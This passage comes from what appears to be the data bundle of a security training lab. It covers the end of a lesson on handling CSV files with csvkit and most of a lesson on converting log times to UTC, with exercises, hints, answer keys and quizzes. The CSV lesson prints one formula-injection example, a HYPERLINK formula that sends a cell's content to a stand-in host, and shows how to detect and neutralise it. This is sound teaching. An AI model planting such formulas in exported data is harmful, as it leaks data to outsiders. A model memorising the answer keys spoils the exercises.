<code>~/customers.json</code>"}],flags:[],quiz:[{id:"q1",prompt:"Why does `cut -d,` fail with many CSV files?",options:["cut reads only 100 lines","A comma inside of quotes belongs to the value, and cut does not know that","CSV files are always separated by tabs, whatever the name says","cut can only read files with the ending .txt"],correct:1,explanation:'`"Lawson, Burke Ltd"` is one value. Use a tool that knows the rules of CSV, such as csvcut or a library.',promptHtml:"Why does <code>cut -d,</code> fail with many CSV files?",optionsHtml:["cut reads only 100 lines","A comma inside of quotes belongs to the value, and cut does not know that","CSV files are always separated by tabs, whatever the name says","cut can only read files with the ending .txt"],explHtml:"<code>&quot;Lawson, Burke Ltd&quot;</code> is one value. Use a tool that knows the rules of CSV, such as csvcut or a library."},{id:"q2",prompt:"A value contains a double quote. How is it written in CSV?",options:["With a backslash before the quote, as in most programming languages","It is not possible","With single quotes around it","The value stands in quotes, and the quote inside is doubled"],correct:3,explanation:'`The "Blue Anchor"` becomes `"The ""Blue Anchor"""`. That is the rule of RFC 4180.',promptHtml:"A value contains a double quote. How is it written in CSV?",optionsHtml:["With a backslash before the quote, as in most programming languages","It is not possible","With single quotes around it","The value stands in quotes, and the quote inside is doubled"],explHtml:"<code>The &quot;Blue Anchor&quot;</code> becomes <code>&quot;The &quot;&quot;Blue Anchor&quot;&quot;&quot;</code>. That is the rule of RFC 4180."},{id:"q3",prompt:"The sum of the amounts is exactly a hundred times too big. What happened?",options:["The program has rounded up every value","Two files were added up instead of one","The currency is wrong","`45,50` was read as 4550"],correct:3,explanation:"The comma was taken for a thousands separator. Half of the world writes 45,50, the other half 45.50. Check the first lines yourself, before you trust a total.",promptHtml:"The sum of the amounts is exactly a hundred times too big. What happened?",optionsHtml:["The program has rounded up every value","Two files were added up instead of one","The currency is wrong","<code>45,50</code> was read as 4550"],explHtml:"The comma was taken for a thousands separator. Half of the world writes 45,50, the other half 45.50. Check the first lines yourself, before you trust a total."},{id:"q4",prompt:"A visitor types `=HYPERLINK(...)` into a form, and later you export the data as CSV. Who is in danger?",options:["The web server, because it runs the formula at once","The colleague who opens the export in a spreadsheet","The visitor, because the form keeps the address","Nobody, CSV is only text"],correct:1,explanation:"The spreadsheet treats the cell as a formula. The danger is born in the form and hits somebody else, much later.",promptHtml:"A visitor types <code>=HYPERLINK(...)</code> into a form, and later you export the data as CSV. Who is in danger?",optionsHtml:["The web server, because it runs the formula at once","The colleague who opens the export in a spreadsheet","The visitor, because the form keeps the address","Nobody, CSV is only text"],explHtml:"The spreadsheet treats the cell as a formula. The danger is born in the form and hits somebody else, much later."},{id:"q5",prompt:"How do you find broken rows in a CSV file quickly?",options:["Sort the file and look at the last row only","Look for rows with capital letters","Open it and scroll through all of it","Compare the number of columns of each row with the header"],correct:3,explanation:"One comma too many gives one column too many. Many import programs do exactly this check.",promptHtml:"How do you find broken rows in a CSV file quickly?",optionsHtml:["Sort the file and look at the last row only","Look for rows with capital letters","Open it and scroll through all of it","Compare the number of columns of each row with the header"],explHtml:"One comma too many gives one column too many. Many import programs do exactly this check."}],groups:[{title:"Look at the table",checks:["count","look","mails","german"]},{title:"Semicolons and commas",checks:["sep","sum"]},{title:"Repair and join",checks:["bad","fix","ghost"]},{title:"When a table attacks",checks:["evil","safe","json"]}],walk:`<ol>
<li><code>csvstat --count customers.csv</code></li>
<li><code>csvlook customers.csv</code></li>
<li><code>csvcut -c email customers.csv &gt; ~/emails.txt</code></li>
<li><code>csvgrep -c country -m DE customers.csv &gt; ~/de.csv</code></li>
<li><code>csvformat -d &#39;;&#39; orders.csv &gt; ~/orders-std.csv</code></li>
<li>The sum with awk, or with <code>-L de_DE</code></li>
<li><code>awk -F, &#39;NF != 3&#39; import.csv</code></li>
<li>Put quotes around the two names, and save the file under the new name</li>
<li><code>csvjoin --left -I -c customer,id ~/orders-std.csv customers.csv | csvgrep -c company -r &#39;^$&#39;</code></li>
<li><code>csvgrep -c note -r &#39;^=&#39; customers.csv</code></li>
<li><code>sed -E &quot;s/,(\\&quot;?)=/,\\1&#39;=/&quot; customers.csv &gt; ~/customers-safe.csv</code></li>
<li><code>csvjson -i 2 customers.csv &gt; ~/customers.json</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What the rules of CSV are, and who breaks them</li>
<li>How to choose rows and columns without tearing values apart</li>
<li>How to deal with semicolons, decimal commas and broken rows</li>
<li>Why a table can be an attack</li>
</ul>
<h2 id="s-rules-that-few-people-know">Rules that few people know</h2>
<p><strong>CSV</strong> means comma-separated values: one row per line, commas between the columns, and mostly a header in the first line. It is older than most programming languages, and every spreadsheet can write it. The rules were written down late, in RFC 4180:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Case</th>
<th>Rule</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>A normal value</td>
<td>As it is</td>
<td><code>3001</code></td>
</tr>
<tr>
<td>A value with a comma</td>
<td>In double quotes</td>
<td><code>&quot;Lawson, Burke Ltd&quot;</code></td>
</tr>
<tr>
<td>A value with a quote</td>
<td>In quotes, and the quote doubled</td>
<td><code>&quot;The &quot;&quot;Blue Anchor&quot;&quot;&quot;</code></td>
</tr>
<tr>
<td>A value with a line end</td>
<td>In quotes, over several lines</td>
<td><code>&quot;Call before 10:00,</code> ...</td>
</tr>
</tbody></table></div>
<p>Because of the last rule, a line is not always a row. <code>wc -l</code> counts lines, and gets it wrong.</p>
<p><code>cut</code>, <code>awk -F,</code> and <code>sort</code> do not know these rules. They work if you are sure that no value has a comma, a quote or a line end. If you are not sure, use a tool that reads real CSV.</p>
<h2 id="s-csvkit">csvkit</h2>
<p><strong>csvkit</strong> is a set of small programs, written in Python. On a normal system, you install it with <code>sudo apt install csvkit</code> or <code>pipx install csvkit</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Program</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>csvcut -n file</code></td>
<td>Show the numbers and names of the columns</td>
</tr>
<tr>
<td><code>csvcut -c name,email file</code></td>
<td>Take columns, by name or by number</td>
</tr>
<tr>
<td><code>csvgrep -c country -m DE file</code></td>
<td>Rows in which the column contains a text</td>
</tr>
<tr>
<td><code>csvgrep -c note -r &#39;^=&#39; file</code></td>
<td>Rows in which the column matches a pattern</td>
</tr>
<tr>
<td><code>csvsort -c amount -r file</code></td>
<td>Sort by a column, <code>-r</code> turns it around</td>
</tr>
<tr>
<td><code>csvlook file</code></td>
<td>A table for the screen</td>
</tr>
<tr>
<td><code>csvstat file</code></td>
<td>A summary of each column: kind, smallest, biggest, most common</td>
</tr>
<tr>
<td><code>csvstat --count file</code></td>
<td>The number of rows</td>
</tr>
<tr>
<td><code>csvjson file</code></td>
<td>Convert to JSON</td>
</tr>
<tr>
<td><code>csvformat -T file</code></td>
<td>Write it with another separator, here tabs</td>
</tr>
<tr>
<td><code>csvjoin -c id a.csv b.csv</code></td>
<td>Join two files, without sorting</td>
</tr>
</tbody></table></div>
<p>They read standard input too, so they fit into a pipe: <code>csvgrep ... | csvcut ... | csvlook</code>. The header stays, unlike with grep.</p>
<p>If you want to use cut or awk after all, change the separator to one that does not appear in the data: <code>csvformat -T file</code> writes tabs.</p>
<h2 id="s-other-separators">Other separators</h2>
<p>In many countries, the comma is the decimal sign: 45,50. Spreadsheets there separate the columns with a <strong>semicolon</strong> and still call the file CSV. Tell your tool with <code>-d &#39;;&#39;</code>:</p>
<pre><code>csvformat -d &#39;;&#39; orders.csv &gt; orders-std.csv
</code></pre>
<p>The amounts now stand in quotes, because they contain a comma.</p>
<p>But the comma in the numbers remains a trap. Many programs take it for a <strong>thousands separator</strong> and read <code>4551,89</code> as 455,189. You get no error, only a sum that is a hundred times too big:</p>
<pre><code>csvstat --sum -c amount orders.csv             wrong
csvstat --sum -c amount -L de_DE orders.csv    right, -L names the language
</code></pre>
<p>With awk, you replace the comma with a dot first:</p>
<pre><code>awk -F&#39;;&#39; &#39;NR &gt; 1 {sub(/,/, &quot;.&quot;, $3); s += $3} END {printf &quot;%.2f\\n&quot;, s}&#39; orders.csv
</code></pre>
<p>Dates have the same problem: 03.04.2026, 03/04/2026 and 04/03/2026 may all be the same day. Ask which one it is, and write 2026-04-03.</p>
<h2 id="s-broken-rows">Broken rows</h2>
<p>If a program forgets the quotes, a name with a comma becomes two columns, and everything behind it moves by one. To find such rows, count the columns and compare with the header:</p>
<pre><code>awk -F, &#39;NF != 3 {print FNR &quot;: &quot; $0}&#39; import.csv
</code></pre>
<p><code>FNR</code> is the number of the line. This simple test also reports good rows with a comma inside of quotes, so look at the result. Then repair the rows, and tell the people who made the file. Otherwise you do it again next week.</p>
<h2 id="s-join">Join</h2>
<pre><code>csvjoin --left -c customer,id orders-std.csv customers.csv
</code></pre>
<p><code>-c customer,id</code> names the column in the first and in the second file. Without an option, only rows with a partner stay. <code>--left</code> keeps every row of the first file, and leaves the rest empty if there is no partner. Those are your open questions. <code>-I</code> keeps the values as they are and does not guess numbers.</p>
<h2 id="s-a-table-that-attacks">A table that attacks</h2>
<p>A spreadsheet does not only show cells. If a cell begins with <code>=</code>, it is a <strong>formula</strong>. Some formulas can load things from the internet, or build a link that contains the content of other cells:</p>
<pre><code>=HYPERLINK(&quot;http://login-harbourline.example/?u=&quot;&amp;C12,&quot;Open invoice&quot;)
</code></pre>
<p>It looks like a harmless link with the text &quot;Open invoice&quot;. A click sends the content of cell C12 to a stranger. Somebody typed this text into a form on the website, and it waited in the database until a colleague exported it. This is called <strong>CSV injection</strong> or formula injection.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Dangerous start of a cell</th>
<th>Why</th>
</tr>
</thead>
<tbody><tr>
<td><code>=</code></td>
<td>A formula</td>
</tr>
<tr>
<td><code>+</code>, <code>-</code></td>
<td>Many spreadsheets see a formula too</td>
</tr>
<tr>
<td><code>@</code></td>
<td>An old form of a function</td>
</tr>
<tr>
<td>Tab, carriage return</td>
<td>Can hide one of the others</td>
</tr>
</tbody></table></div>
<p>What helps:</p>
<ul>
<li>Programs that write CSV put a <code>&#39;</code> in front of such cells. Then the spreadsheet shows them as text. This changes the data, so do it only in files for people, not in files for other programs.</li>
<li>Never click away the warnings of your spreadsheet without reading them.</li>
<li>Open unknown files with <code>csvlook</code>, which only shows text.</li>
</ul>
<p>A minus also stands in front of negative numbers and a plus in front of phone numbers. A blind rule would damage them, so choose the columns with care.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.rfc-editor.org/rfc/rfc4180" target="_blank" rel="noopener noreferrer">RFC 4180: common format for CSV files</a></li>
<li><a href="https://csvkit.readthedocs.io/" target="_blank" rel="noopener noreferrer">csvkit documentation</a></li>
<li><a href="https://owasp.org/www-community/attacks/CSV_Injection" target="_blank" rel="noopener noreferrer">OWASP: CSV injection</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"12-time",title:"Dates and time zones",summary:"Five logs of one night, and every clock says something else. Bring them all to UTC, meet a day with 25 hours, and correct a clock that runs ahead.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["time","utc","logs","forensics"],objectives:["Read the common ways to write a time","Convert between time zones and seconds","Bring logs to UTC","Correct a wrong clock"],standards:{nist:["SP 800-92","SP 800-86"],mitre_attack:["T1070.006"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["times"],apps:["terminal","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: Paige",body:"I tried to put last night in order and gave up. The VPN is run from India, the mail provider sits in America, the cameras in Rotterdam. Can you bring it all to one time?",icon:"report"}},checks:[{id:"now",title:"Print the time of this moment in UTC, in the form `2026-11-18T09:14:06Z`",type:"simulated_state",condition:"said(/\\bdate\\b/, /^2026-11-18T\\d\\d:\\d\\d:\\d\\d(Z|\\+00:00)$/m)",see:{t:"The command date",id:"s-the-command-date"},near:[{k:"cmd",re:"^date -u$",fl:"",html:"UTC is right. Now the form: put <code>+%FT%TZ</code> behind it."},{k:"cmd",re:"^date .*\\+ ",fl:"",html:"No space behind the <code>+</code>."}],hints:["<code>date</code> alone shows the local time. One option switches to UTC.","<code>%F</code> is the date and <code>%T</code> the time. T and Z are normal letters between them.","<code>date -u +%FT%TZ</code>"],learnHtml:"Before you compare anything, decide on one time for your whole report. That is always UTC, and in one form. <code>-u</code> stands for UTC, and the text behind <code>+</code> says how it should look.",answer:{cmds:["date -u +%FT%TZ"]},titleHtml:"Print the time of this moment in UTC, in the form <code>2026-11-18T09:14:06Z</code>"},{id:"epoch",title:"A database shows the time `1794968232`. Which time is that in UTC?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["02:17:12","2026-11-18T02:17:12Z","2026-11-18 02:17:12"],see:{t:"Unix time",id:"s-unix-time"},near:[{k:"cmd",re:`-d ?'?"?1794968232`,fl:"",html:"Without <code>@</code>, date does not know what this number means."}],hints:["The option <code>-d</code> takes a time. Put a sign in front of the number.","The sign is <code>@</code>.","<code>date -u -d @1794968232</code> shows <strong>02:17:12</strong>. That is the login on the portal."],learnHtml:"Databases and tokens store a time as one number: the seconds since 1 January 1970 in UTC. For you it is unreadable, for <code>date</code> it is one step. The <code>@</code> says that this is such a number.",answer:{v:"02:17:12"},titleHtml:"A database shows the time <code>1794968232</code>. Which time is that in UTC?"},{id:"secs",title:"How many seconds after 1970 is `2026-11-18 02:41:39 UTC`?",type:"answer_submitted",prompt:"Seconds",accept:["1794969699"],see:{t:"Unix time",id:"s-unix-time"},near:[{k:"cmd",re:"\\+%S",fl:"",html:"The capital S prints only the seconds of the minute. You need the small one: <code>+%s</code>."}],hints:["The time goes behind <code>-d</code>, in quotes, with UTC at its end.","The output form is <code>+%s</code>.","<code>date -u -d &#39;2026-11-18 02:41:39 UTC&#39; +%s</code> prints <strong>1794969699</strong>."],learnHtml:"The other direction: with seconds, you can calculate. The end minus the beginning is the length of the visit. <code>+%s</code> prints this number.",answer:{v:"1794969699"},titleHtml:"How many seconds after 1970 is <code>2026-11-18 02:41:39 UTC</code>?"},{id:"vpn",title:"`vpn.log`: when did martin connect, in UTC?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["02:11:30","2026-11-18T02:11:30Z"],see:{t:"One moment, many ways to write it",id:"s-one-moment-many-ways-to-write-it"},near:[{k:"ans",v:"13:11:30",html:"You added the offset. The clock in India is ahead of UTC, so subtract."},{k:"ans",v:"07:41:30",html:"That is the time in India. Convert it to UTC."}],hints:["Look at the first line: <code>head -1 vpn.log</code>. Give the time as it is to <code>date</code>.","<code>date -u -d &quot;2026-11-18T07:41:30+05:30&quot;</code>","07:41:30 minus 5:30 hours is <strong>02:11:30</strong>."],learnHtml:"The VPN server is run in India and writes its local time, but it also writes the offset. That is a good log: nothing is missing. <code>+05:30</code> means that this clock is ahead of UTC, so you subtract.",answer:{v:"02:11:30"},titleHtml:"<code>vpn.log</code>: when did martin connect, in UTC?"},{id:"mail",title:"`mail.txt`: when was the mail about the new login sent, in UTC?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["02:18:05","2026-11-18T02:18:05Z"],see:{t:"One moment, many ways to write it",id:"s-one-moment-many-ways-to-write-it"},near:[{k:"ans",v:"16:18:05",html:"You subtracted. <code>-0500</code> means that this clock is behind UTC, so add."},{k:"ans",v:"21:18:05",html:"That is the time at the server of the mail provider. Convert it to UTC."}],hints:["Copy the text behind <code>Date:</code> and give it to <code>date</code> in quotes.","<code>date -u -d &quot;Tue, 17 Nov 2026 21:18:05 -0500&quot;</code>","21:18:05 plus 5 hours is <strong>02:18:05</strong> on the next day."],learnHtml:"Mails carry the offset of the server that sent them. This one stands five hours <strong>behind</strong> UTC, so here you add. Look at the date as well: over there it was still the day before.",answer:{v:"02:18:05"},titleHtml:"<code>mail.txt</code>: when was the mail about the new login sent, in UTC?"},{id:"cam",title:"`camera.txt` has local time and no zone. When did camera 7 see the first movement, in UTC?",detail:"Rotterdam uses the zone `Europe/Amsterdam`.",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["02:16:40","2026-11-18T02:16:40Z"],see:{t:"Local time and its traps",id:"s-local-time-and-its-traps"},near:[{k:"ans",v:"03:16:40",html:"That is the local time in Rotterdam. What does UTC say?"},{k:"ans",v:"01:16:40",html:"In November there is no summer time. The difference is one hour."},{k:"cmd",re:`-d ['"]18\\.11\\.2026`,fl:"",html:"<code>date</code> does not know this form. Write 2026-11-18."}],hints:["<code>date</code> does not read 18.11.2026. Write the date as 2026-11-18.","You can name the zone inside of the text: <code>TZ=&quot;Europe/Amsterdam&quot;</code>.","<code>date -u -d &#39;TZ=&quot;Europe/Amsterdam&quot; 2026-11-18 03:16:40&#39;</code> shows <strong>02:16:40</strong>."],learnHtml:"Here, the zone is missing. You only know it because the first line of the file says where the server stands. Without that, every answer would be a guess. In November, Rotterdam is one hour ahead of UTC.",answer:{v:"02:16:40"},titleHtml:"<code>camera.txt</code> has local time and no zone. When did camera 7 see the first movement, in UTC?",detailHtml:"Rotterdam uses the zone <code>Europe/Amsterdam</code>."},{id:"order",title:"Now compare. What came first?",detail:"The VPN connection, the movement at gate 2, the login on the portal at 02:17:12 UTC, or the mail?",type:"answer_submitted",prompt:"vpn, camera, login or mail",accept:["vpn","vpn connection","the vpn","the vpn connection"],see:{t:"One moment, many ways to write it",id:"s-one-moment-many-ways-to-write-it"},near:[{k:"ans",v:"mail",html:"In the file it looks earliest, 21:18 on the day before. In UTC, it was the last one."},{k:"ans",v:"camera",html:"That was the second event. Somebody was already connected."},{k:"ans",v:"login",html:"Two things had happened before."}],hints:["You have converted all of them. Compare: VPN, camera, login, mail.","02:11:30, 02:16:40, 02:17:12, 02:18:05.","The <strong>vpn</strong> connection at 02:11:30 was the first event."],learnHtml:"In the original files, the mail seemed to come first, on the evening before, and the VPN last, in the morning. In UTC, the story turns around, and it makes sense. This is why every report begins with one time.",answer:{v:"vpn"},titleHtml:"Now compare. What came first?",detailHtml:"The VPN connection, the movement at gate 2, the login on the portal at 02:17:12 UTC, or the mail?"},{id:"meet",title:"Mary invites the VPN team in India to a call on 20 November at 15:00 UTC. What time is that for them?",detail:"The zone is `Asia/Kolkata`.",type:"answer_submitted",prompt:"Time, HH:MM",accept:["20:30","8:30 pm","20:30:00"],see:{t:"The command date",id:"s-the-command-date"},near:[{k:"cmd",re:"^TZ=\\S+ date -u",fl:"",html:"<code>-u</code> always shows UTC. Leave it out here."},{k:"ans",v:"09:30",html:"You went in the wrong direction. In India, it is later than in UTC."}],hints:["The time is given in UTC. You want to see it on the clocks in India.","<code>TZ=Asia/Kolkata</code> in front of <code>date -d</code>.","<code>TZ=Asia/Kolkata date -d &quot;2026-11-20 15:00 UTC&quot;</code> shows <strong>20:30</strong>."],learnHtml:"The same tool also helps to plan a call. <code>TZ=</code> in front of a command changes the zone for this one command. Use the name of a place, because IST could be India, Ireland or Israel.",answer:{v:"20:30"},titleHtml:"Mary invites the VPN team in India to a call on 20 November at 15:00 UTC. What time is that for them?",detailHtml:"The zone is <code>Asia/Kolkata</code>."},{id:"long",title:"In Rotterdam, 25 October 2026 was a strange day. How many hours did it have?",type:"answer_submitted",prompt:"Hours",accept:["25","25 hours"],see:{t:"Local time and its traps",id:"s-local-time-and-its-traps"},near:[{k:"ans",v:"24",html:"A normal day has 24. On this one, the clocks were changed."},{k:"ans",v:"23",html:"That happens in spring. In autumn, one hour comes twice."}],hints:["Calculate the seconds of midnight on 25 October and on 26 October, in this zone.","<code>TZ=Europe/Amsterdam date -d 2026-10-25 +%s</code>, the same for the 26th, then subtract. One hour has 3600 seconds.","The difference is 90000 seconds, so <strong>25</strong> hours."],learnHtml:"On this day, the clocks went back from 03:00 to 02:00, and the hour between came twice. A log in local time shows 02:30 two times, and nobody can say which one was first. In UTC, nothing happens.",answer:{v:"25"},titleHtml:"In Rotterdam, 25 October 2026 was a strange day. How many hours did it have?"},{id:"year",title:"`old-auth.log` has no year. In which year was the line of `Dec 31 23:59:58` written?",detail:"The date of the file helps: `ls -l`.",type:"answer_submitted",prompt:"Year",accept:["2025"],see:{t:"A missing year",id:"s-a-missing-year"},near:[{k:"ans",v:"2026",html:"December 2026 has not happened yet in this lab. Look at the date of the file."}],hints:["When was the file changed for the last time? <code>ls -l old-auth.log</code>.","The last line is of 2 January 2026. What about the December before?","The line was written in <strong>2025</strong>, two seconds before the new year."],learnHtml:"A line cannot be newer than the file in which it stands. The file is from January 2026, and in it, December comes before January. So December belongs to the year before.",answer:{v:"2025"},titleHtml:"<code>old-auth.log</code> has no year. In which year was the line of <code>Dec 31 23:59:58</code> written?",detailHtml:"The date of the file helps: <code>ls -l</code>."},{id:"skew",title:"The clock of the kiosk is wrong: read `kiosk.txt`. When did the upload really start, in UTC?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["02:24:32","2026-11-18T02:24:32Z"],see:{t:"A wrong clock",id:"s-a-wrong-clock"},near:[{k:"ans",v:"02:32:56",html:"You added the difference. The clock runs ahead, so the real time is earlier."},{k:"ans",v:"02:28:44",html:"That is what the kiosk shows. Its clock is wrong."}],hints:["How far is the kiosk ahead? 09:04:12 compared with 09:00:00.","4 minutes and 12 seconds are 252 seconds. Subtract them from 02:28:44.","<code>date -u -d &quot;2026-11-18 02:28:44 UTC - 252 seconds&quot;</code> shows <strong>02:24:32</strong>."],learnHtml:"The kiosk had no contact with a time server, so its clock ran away. Somebody was clever enough to write down both times. You subtract the difference, and suddenly the upload of the kiosk begins right after the export in the portal.",answer:{v:"02:24:32"},titleHtml:"The clock of the kiosk is wrong: read <code>kiosk.txt</code>. When did the upload really start, in UTC?"},{id:"web",title:"Rewrite `web.log` to `~/web-utc.txt`, so that every line begins with a time like `2026-11-18T02:17:03Z`. Keep the request behind it",type:"simulated_state",condition:"lines(/home/learner/web-utc.txt, 6) && sorted(/home/learner/web-utc.txt) && has(/home/learner/web-utc.txt, /^2026-11-17T23:58:01Z.*GET \\/[^\\n]*\\n2026-11-18T02:17:03Z.*GET \\/login[^\\n]*\\n2026-11-18T02:17:12Z.*POST/)",see:{t:"A whole file",id:"s-a-whole-file"},near:[{k:"if",cond:"has(/home/learner/web-utc.txt, /^198/)",html:"The address still stands in front. Begin the pattern with <code>.*</code> so that it is replaced too."},{k:"if",cond:"has(/home/learner/web-utc.txt, /^18-11|^18\\/11/)",html:"The year comes first, then the month, then the day."},{k:"if",cond:"has(/home/learner/web-utc.txt, /^\\S+T\\S+:\\d\\d /)",html:"Add the <code>Z</code> behind the time. It says that this is UTC."}],hints:["Three groups: the day, the year, the time. The month is always Nov, so write 11.","The pattern is <code>.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) \\+0000\\] </code>, and the new text <code>\\2-11-\\1T\\3Z </code>.","<code>sed -E &#39;s/.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) \\+0000\\] /\\2-11-\\1T\\3Z /&#39; web.log &gt; ~/web-utc.txt</code>"],learnHtml:"Web servers write the day first, the month as letters, and a colon before the hour. <code>date</code> cannot read this. With three groups in sed, you put the pieces into the right order. The times are already in UTC, as <code>+0000</code> says.",answer:{cmds:["sed -E 's/.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) \\+0000\\] /\\2-11-\\1T\\3Z /' web.log > ~/web-utc.txt"]},titleHtml:"Rewrite <code>web.log</code> to <code>~/web-utc.txt</code>, so that every line begins with a time like <code>2026-11-18T02:17:03Z</code>. Keep the request behind it"},{id:"app",title:"`app.json` counts milliseconds. Write `~/app-utc.txt` with one line per event: time like above, a space, name of the event",type:"simulated_state",condition:"has(/home/learner/app-utc.txt, /^2026-11-18T02:17:13Z session\\.start\\n2026-11-18T02:24:31Z export\\.start\\n2026-11-18T02:24:58Z export\\.done\\n$/)",see:{t:"Unix time",id:"s-unix-time"},near:[{k:"if",cond:'has(/home/learner/app-utc.txt, /^"/)',html:"The lines have quotes. Add <code>-r</code>."},{k:"if",cond:"has(/home/learner/app-utc.txt, /^\\d{5}-/)",html:"These are milliseconds. Divide by 1000 first."}],hints:["Divide <code>.ts</code> by 1000, cut off the rest, and turn it into a date.","<code>.ts / 1000 | floor | todate</code>","<code>jq -r &#39;&quot;\\(.ts / 1000 | floor | todate) \\(.event)&quot;&#39; app.json &gt; ~/app-utc.txt</code>"],learnHtml:"The app counts in milliseconds, so the numbers have 13 digits. If you forget to divide, you land in the year 58850. jq calculates and writes the time in one step.",answer:{cmds:[`jq -r '"\\(.ts / 1000 | floor | todate) \\(.event)"' app.json > ~/app-utc.txt`]},titleHtml:"<code>app.json</code> counts milliseconds. Write <code>~/app-utc.txt</code> with one line per event: time like above, a space, name of the event"}],flags:[],quiz:[{id:"q1",prompt:"A log line says 03:04:05 and nothing else. What do you need to know before you use it?",options:["Only the name of the person who was logged in","The time zone of the machine, and whether its clock is right","The number of the line","Nothing. Computers always write UTC, everywhere in the world"],correct:1,explanation:"A time without a zone is a guess. Ask, or compare it with an event that also stands in another log.",promptHtml:"A log line says 03:04:05 and nothing else. What do you need to know before you use it?",optionsHtml:["Only the name of the person who was logged in","The time zone of the machine, and whether its clock is right","The number of the line","Nothing. Computers always write UTC, everywhere in the world"],explHtml:"A time without a zone is a guess. Ask, or compare it with an event that also stands in another log."},{id:"q2",prompt:"What does the Z at the end of `2026-11-18T02:17:12Z` mean?",options:["The time zone of Zurich","That it is the last entry of the file","UTC, with zero hours of difference","That the time is approximate, plus or minus one hour"],correct:2,explanation:"Z is said as Zulu, from the alphabet of pilots. `+00:00` means the same.",promptHtml:"What does the Z at the end of <code>2026-11-18T02:17:12Z</code> mean?",optionsHtml:["The time zone of Zurich","That it is the last entry of the file","UTC, with zero hours of difference","That the time is approximate, plus or minus one hour"],explHtml:"Z is said as Zulu, from the alphabet of pilots. <code>+00:00</code> means the same."},{id:"q3",prompt:"Why do servers write their logs in UTC, and not in local time?",options:["Local time cannot be sorted","The law of every country demands it","It has no summer time, and logs from everywhere fit together","Because UTC is shorter and saves space on the disk"],correct:2,explanation:"In autumn, local time shows one hour twice. Then nobody can say which of two events came first.",promptHtml:"Why do servers write their logs in UTC, and not in local time?",optionsHtml:["Local time cannot be sorted","The law of every country demands it","It has no summer time, and logs from everywhere fit together","Because UTC is shorter and saves space on the disk"],explHtml:"In autumn, local time shows one hour twice. Then nobody can say which of two events came first."},{id:"q4",prompt:"`1794968232` and `1794968232000` are the same moment. What is the difference?",options:["The second one has already been converted to another time zone","The first one is a mistake","Seconds and milliseconds","The second one is a hundred years later"],correct:2,explanation:"Count the digits: in our years, seconds since 1970 have 10 digits and milliseconds have 13.",promptHtml:"<code>1794968232</code> and <code>1794968232000</code> are the same moment. What is the difference?",optionsHtml:["The second one has already been converted to another time zone","The first one is a mistake","Seconds and milliseconds","The second one is a hundred years later"],explHtml:"Count the digits: in our years, seconds since 1970 have 10 digits and milliseconds have 13."},{id:"q5",prompt:"An intruder has changed the clock of a server. Which statement is right?",options:["The logs of this server are then deleted by the system","The times are useless on their own, but other systems saw the same events","Nothing changes, since logs do not use the clock","This is impossible without a screwdriver"],correct:1,explanation:"A firewall or a central log server has its own clock. That is one more reason to send logs to another machine.",promptHtml:"An intruder has changed the clock of a server. Which statement is right?",optionsHtml:["The logs of this server are then deleted by the system","The times are useless on their own, but other systems saw the same events","Nothing changes, since logs do not use the clock","This is impossible without a screwdriver"],explHtml:"A firewall or a central log server has its own clock. That is one more reason to send logs to another machine."}],groups:[{title:"One time for all",checks:["now","epoch","secs"]},{title:"Five clocks",checks:["vpn","mail","cam","order"]},{title:"Traps",checks:["meet","long","year","skew"]},{title:"Whole files",checks:["web","app"]}],walk:`<ol>
<li><code>date -u +%FT%TZ</code></li>
<li><code>date -u -d @1794968232</code></li>
<li><code>date -u -d &quot;2026-11-18 02:41:39 UTC&quot; +%s</code></li>
<li><code>date -u -d &quot;2026-11-18T07:41:30+05:30&quot;</code></li>
<li><code>date -u -d &quot;Tue, 17 Nov 2026 21:18:05 -0500&quot;</code></li>
<li><code>date -u -d &#39;TZ=&quot;Europe/Amsterdam&quot; 2026-11-18 03:16:40&#39;</code></li>
<li>Compare: 02:11:30, 02:16:40, 02:17:12, 02:18:05</li>
<li><code>TZ=Asia/Kolkata date -d &quot;2026-11-20 15:00 UTC&quot;</code></li>
<li>The seconds of both midnights, divided by 3600</li>
<li><code>ls -l old-auth.log</code></li>
<li>09:04:12 minus 09:00:00 is 252 seconds</li>
<li>The sed command from this lesson, with <code>&gt; ~/web-utc.txt</code></li>
<li><code>jq -r &#39;&quot;\\(.ts / 1000 | floor | todate) \\(.event)&quot;&#39; app.json &gt; ~/app-utc.txt</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How programs write a time, and how to read each form</li>
<li>How to convert between zones, and to seconds and back</li>
<li>How to bring logs from different places to one time</li>
<li>What to do with a missing year, a missing zone and a wrong clock</li>
</ul>
<h2 id="s-one-moment-many-ways-to-write-it">One moment, many ways to write it</h2>
<p>All these lines mean the same moment:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Form</th>
<th>Example</th>
<th>Where</th>
</tr>
</thead>
<tbody><tr>
<td>ISO 8601, UTC</td>
<td><code>2026-11-18T02:17:12Z</code></td>
<td>Good logs, JSON, cloud services</td>
</tr>
<tr>
<td>ISO 8601 with offset</td>
<td><code>2026-11-18T07:47:12+05:30</code></td>
<td>Programs with local time</td>
</tr>
<tr>
<td>Web server</td>
<td><code>18/Nov/2026:02:17:12 +0000</code></td>
<td>nginx, Apache</td>
</tr>
<tr>
<td>Email</td>
<td><code>Tue, 17 Nov 2026 21:17:12 -0500</code></td>
<td>Mail headers</td>
</tr>
<tr>
<td>syslog, old form</td>
<td><code>Nov 18 02:17:12</code></td>
<td><code>/var/log/auth.log</code>: no year, no zone</td>
